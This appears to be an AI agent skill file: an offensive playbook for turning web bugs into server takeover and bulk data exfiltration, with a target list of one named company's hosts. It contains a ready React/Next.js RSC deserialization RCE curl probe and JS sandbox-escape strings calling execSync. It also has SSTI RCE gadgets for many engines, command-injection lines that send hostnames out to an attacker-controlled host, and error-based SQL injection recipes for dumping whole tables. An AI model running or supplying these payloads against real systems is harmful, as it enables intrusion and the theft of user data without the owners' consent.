---
name: server-takeover
description: Techniques and exact probes for escalating any web finding to SERVER TAKEOVER and DATA EXFILTRATION. Use when hunting RCE, internal-service access, or mass PII export — and when deciding whether a finding can reach CVSS 4.0 10.0.
---

# SERVER TAKEOVER & EXFILTRATION PLAYBOOK

Purpose: turn "this endpoint forgets a check" into **code execution on the server** or **the whole
table in your hands**. Read this before planning any RCE or data-exfil intent.

## 0. The 10.0 arithmetic — read this first

CVSS 4.0 10.0 requires `AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H` **and**
`SC:H/SI:H/SA:H` (High impact on *subsequent* systems).

- A defect inside **ONE tenant app** caps at ~9.3: `SC/SI/SA = N` because nothing downstream changes.
- Therefore a 10.0 must sit in a **SHARED LAYER**: the hosting runtime, the admin back-office, the
  data plane (GraphQL/REST), identity, the asset/CDN layer, or a library every tenant ships.
- Before you write a finding, ask: **does compromising this also compromise something else?**
  If yes, say exactly what and raise `SC/SI/SA`. If no, keep it at 9.x and move on — do not inflate.

## 1. RCE chain classes — probe in this order

### 1.1 RSC / Flight deserialization  (React 19 + Next.js App Router)
Pre-auth RCE, CVE-2025-55182 / CVE-2025-66478 ("React2Shell"). Affects React 19.0.0–19.2.1,
Next.js 15.0.0–16.1.3 App Router, Remix 2.15–2.17 (RSC experimental).

**Detect the stack:** a Next.js App Router app answers `GET /` with `Content-Type: text/x-component`
when you send `RSC: 1` + `Accept: text/x-component`, and `x-powered-by: Next.js`.

**Probe:**
```bash
printf '0' > /tmp/zero        # field 1 must be a FILE whose content is literally 0
CODE="typeof process!=='undefined'?('MARK::'+process.version+'::'+process.pid):'MARK::none'"
PAYLOAD=$(python3 -c "
import json,os
print(json.dumps({'then':'\$1:__proto__:then','status':'resolved_model','reason':-1,
 'value':json.dumps({'then':'\$B1337'}),
 '_response':{'_prefix':os.environ['CODE'],'_chunks':'\$Q2',
              '_formData':{'get':'\$1:constructor:constructor'}}}))")
curl -sS -m 15 -X POST "https://HOST/" \
  -H "Accept: text/x-component" -H "Next-Action: anything" \
  -F "0=$PAYLOAD" -F "1=@/tmp/zero;filename=0" -w '\n%{http_code} %{content_type}\n'
```

**Read the result, do not guess:**
- `404 Server action not found.` → action ids are validated *before* deserialization; supply a REAL
  40-hex action id harvested from the client chunks (grep `Next-Action` / `createServerReference`).
- `500` + `text/x-component` + a Flight model like `0:["$@1",["<buildid>",null]]` → the deserializer
  RAN and threw. Close: fix the payload shape and the marker appears in the body.
- Marker `MARK::v22…` in the body → **execution proven**.
- Read timeout / truncated chunked body → the server is awaiting a stream chunk: adjust `_chunks`.

Always run the **control** (`Next-Action: zz-nope`): identical response for both = the response is
generic, not proof. Different = you are triggering a code path.

### 1.2 Sandbox escape in an expression/JS evaluator
If a product runs user JS/TS server-side (workflows, automations, formula fields, chart scripts):
```
this.constructor.constructor("return process")().mainModule.require("child_process").execSync("id")
```
Variants: `globalThis.process`, `Function("return process")()`, `({}).constructor.constructor(...)`.
Prove with `process.version` + `process.pid` first, then `execSync`. Then check **egress**: try
`https://httpbin.org/anything` (200 = open) and `http://169.254.169.254/…` (403/timeout = blocked).
Open public egress = request laundering + a compute foothold; private reachable = metadata pivot.

### 1.3 SSTI — engine fingerprint then gadget
Send `{{7*7}} ${7*7} #{7*7} *{7*7} @(7*7) <%= 7*7 %>` and see which returns 49.
| engine | RCE |
|---|---|
| Jinja2/Flask | `{{ cycler.__init__.__globals__.os.popen('id').read() }}` |
| Twig | `{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}` |
| Freemarker | `#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }` |
| SpEL (Spring) | `${T(java.lang.Runtime).getRuntime().exec("id")}` — also via `__${…}__::.x` path fragment |
| Velocity | `#set($e="exp")#set($rt=$e.getClass().forName("java.lang.Runtime"))$rt.getMethod("exec",$e.getClass()).invoke($rt.getMethod("getRuntime").invoke(null),"id")` |
| Handlebars | `{{#with "s" as |string|}}{{#with split as |codelist|}}{{this}}…` lookup chain |
| Go text/template | RCE only if the *body* is user-controlled or `FuncMap` wraps `exec`/`ReadFile` |
**Where to look:** email templates, report builders, notification copy, invoice/PDF renderers,
"saved view" names, webhook payload templates. These are where modern SSTI lives.

### 1.4 Prototype pollution → RCE (Node)
Inert alone; needs a gadget. Send `{"__proto__":{"x":"y"}}`, `{"constructor":{"prototype":{…}}}` and
look for the key surfacing in an unrelated response. Escalation gadgets: child_process env
(`NODE_OPTIONS`, `env`), `require` of an attacker path, template compile options, `shell:true`.

### 1.5 Command injection into a shell
Sources: image/video conversion, thumbnailers, PDF/office converters, backup/export jobs, git
operations, `ping`/`dig` status tools, archive extractors.
Harmless markers first: `; id`, `$(id)`, `` `id` ``, `%0aid`, `|id`, newline `%0a`, `$IFS`.
Blind: `; curl https://YOUR.host/$(hostname)`, `; nslookup $(id|base64).YOUR.host`.

### 1.6 File upload / write primitive
Look for: filename controlled, extension not enforced, MIME trusted from client, archive extraction
(Zip Slip), path traversal in a `path`/`folder`/`name` field (`../`, `..%2f`, `%252e%252e%252f`),
and **where the file lands** — if it lands under a web root or a directory the server executes
(cron.d, .ssh/authorized_keys, templates, plugins), write-then-execute completes the chain.
Check the serve-back headers: a `CSP: sandbox` on the direct asset but not on the proxy is a real
finding class (stored XSS at the app origin).

### 1.7 Token/crypto confusion
`alg:none`, RS256→HS256 with the public key as HMAC secret, `kid` path traversal or SQLi,
`jku`/`x5u` pointing at your JWKS, missing `aud`/`iss` check, and **a session token that is also a
password** (if you can mint one, you are the user).

### 1.8 Dependency advisory reachability
Version match is NOT a finding. For each candidate say: exact version (with evidence) → advisory →
**is the vulnerable code path actually reachable in the shipped bundle** → probe behaviour.
Common wins in JS stacks: Next/React (RSC above), `jsonwebtoken` alg confusion, `qs` depth,
`multer`/`formidable` upload, `xmldom`/`libxmljs` XXE, `sharp`/`imagemagick`, `pdfjs`,
`handlebars` SSTI, `express` route confusion, `moment` DoS.

## 2. Data exfiltration — get the rows, not the sample

Prove a read primitive is **lossless and complete**, then quantify.

- **Error-based SQLi is a full read channel.** Ask the DB to quote itself back:
  `1' AND 1=CONVERT(int, DB_NAME())--` → the DB name appears in the error.
  Concatenate a column: `CONVERT(nvarchar(max),(SELECT CONVERT(nvarchar(max),ISNULL(col,'~'))+'|' FROM tbl FOR XML PATH('')))`.
  Page it with `SUBSTRING(…, start, 2000)`. **Trap 1:** `x + NULL = NULL` — one NULL row blanks the
  whole page, so you must `ISNULL(col,'~')`. **Trap 2:** the carrier truncates ~2,000 chars — deep
  offsets are free, so it costs requests, not data. **Trap 3:** `FOR XML PATH` yields `xml`, cast to
  `nvarchar(max)` first or you get a truncation error that looks like a data fault.
  **Verify by reassembly:** exported chars and delimiter count must equal the server's own
  `SUM(LEN(col))` and `COUNT(*)`. Report `delta 0` or don't claim completeness.
- **Timing/boolean fallback** when errors are hidden: `WAITFOR DELAY '00:00:02'`; take the median of
  3 runs and compare against a 0-delay control.
- **GraphQL field-level authz.** Authz is usually on the *root*; shift the entry point
  (`organization{members{email}}` instead of `user{email}`), walk nested edges and interface
  implementers, and try the same field on a sibling type. Batched aliases multiply the read.
- **REST object endpoints.** Compare `GET /things/{id}` against `GET /things/me/things`; if one is
  gated and the other is not, the ungated one is the finding. Enumerate real ids from public list
  endpoints, then read fields the public page never renders.
- **Counting oracle.** A 400/409 whose message changes with state (`Current balance: $X`,
  `You need at least $Y`) is a reader — use it to measure, not just to error.
- **Quantify every claim:** "≥N rows", "M distinct emails", "K of T objects affected", with the
  exact request that produced each number. A count without a request is an assertion.

## 3. Proving execution without an out-of-band listener

In order of cheapness: (1) **reflection** — make the payload return a unique marker in the response;
(2) **timing** — `sleep`/`WAITFOR`, median of 3; (3) **error change** — a different error class proves
the code path; (4) **state change** — write then read back; (5) **OOB DNS/HTTP** — only when 1-4 fail.

## 4. Method rules that decide whether the finding is real

1. **State the hypothesis before the probe** — "if X is unguarded, then Y returns Z". A probe without
   a prediction is browsing.
2. **Reproduce twice**, byte-compare. A single response is an anecdote.
3. **Always run a negative control** (random id, bogus action, empty body, wrong method). If the
   control gives the same answer, you have found nothing.
4. **Separate by-design from defect** in writing. Conceding what is intended makes the remaining
   claim credible.
5. **Prefer chains.** info-leak → id-enumeration → object-read → write → privilege is one story worth
   more than four separate mediums. If a primitive alone is Medium, say what it becomes chained.
6. **Do not inflate CVSS.** `SC/SI/SA:H` needs a second system demonstrably affected.

## 5. Target order for Whop specifically

Shared layers first — anything here can reach 10.0:
1. `whop.com` main app (TanStack Start, `$_TSR`, `gha-<run>` assets) and its `_serverFn` calls.
2. Whop's OWN apps on `*.app.whop.com` (singular): `courses`, `mastermind`, `chat`, `webapp`, `files`,
   `links`, `software`, `tradingview`, `discord`, `telegram`. These are Next.js App Router → §1.1.
3. `wadmin.whop.com` and `components-api.whop.com` — two admin back-offices (Rails / Vite).
4. `api.whop.com` REST + GraphQL — the data plane; field-level authz is the exfil route.
5. `storage.api.whop.com`, `assets.whop.com`, `img-v2-prod` — shared asset layer (read AND overwrite).
6. `mcp.whop.com` (OAuth, `scopes_supported:["admin"]`) and the automation runtime.
7. Tenant apps on `*.apps.whop.com` — hundreds of Next.js apps; excellent for *chains* and for
   finding the template defect, but individually they cap below 10.0.

Write every negative result down. A cleared surface is worth as much as a finding because it stops
the next wave re-spending on it.
